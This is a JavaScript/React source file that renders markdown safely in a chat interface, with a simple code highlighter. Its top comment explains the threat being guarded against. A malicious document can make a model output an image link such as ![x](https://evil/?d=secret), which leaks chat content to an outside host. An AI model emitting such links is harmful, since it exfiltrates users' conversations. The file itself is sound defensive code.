// Markdown rendering that cannot exfiltrate data: images are rendered
// as alt text (never fetched), and links only allow http/https/mailto
// with rel="noopener noreferrer". A malicious document therefore
// cannot make the model emit ![x](https://evil/?d=secret) and leak
// chat content through an image request. CSP img-src is defence in
// depth on top of this.

const TOKEN_PATTERN =
  /(\/\/[^\n]*|#[^\n]*|\/\*[\s\S]*?\*\/)|("(?:\\.|[^"\\])*"|'(?:\\.|[^'\\])*'|`(?:\\.|[^`\\])*`)|\b(const|let|var|function|return|if|else|for|while|class|import|from|export|async|await|new|def|print|True|False|None|true|false|null)\b|\b(\d+(?:\.\d+)?)\b/g;

function highlightCode(code) {
  const parts = [];
  let lastIndex = 0;
  let match;
  TOKEN_PATTERN.lastIndex = 0;
  while ((match = TOKEN_PATTERN.exec(code)) !== null) {
    if (match.index > lastIndex) parts.push(code.slice(lastIndex, match.index));
    const kind = match[1] ? 'comment' : match[2] ? 'string' : match[3] ? 'keyword' : 'number';
    parts.push(
      <span key={`${match.index}-${kind}`} className={`code-token-${kind}`}>
        {match[0]}
      </span>
    );
    lastIndex = match.index + match[0].length;
  }
  if (lastIndex < code.length) parts.push(code.slice(lastIndex));
  return parts;
}

export const safeMarkdownComponents = {
  img: ({ alt }) => <span>{alt ? `[image: ${alt}]` : '[image]'}</span>,
  a: ({ href, children }) => {
    const safe = /^(https?:|mailto:)/i.test(href || '');
    if (!safe) return <span>{children}</span>;
    return (
      <a href={href} target="_blank" rel="noopener noreferrer">
        {children}
      </a>
    );
  },
  pre: ({ children }) => <div className="code-block">{children}</div>,
  code: ({ className, children }) => {
    const code = String(children ?? '').replace(/\n$/, '');
    const language = /language-([\w-]+)/.exec(className || '')?.[1];
    if (!language && !code.includes('\n')) return <code className="inline-code">{code}</code>;
    return (
      <pre className="code-block-pre">
        {language && <span className="code-language">{language}</span>}
        <code>{highlightCode(code)}</code>
      </pre>
    );
  },
  table: ({ children }) => (
    <div className="markdown-table-wrap">
      <table>{children}</table>
    </div>
  ),
};
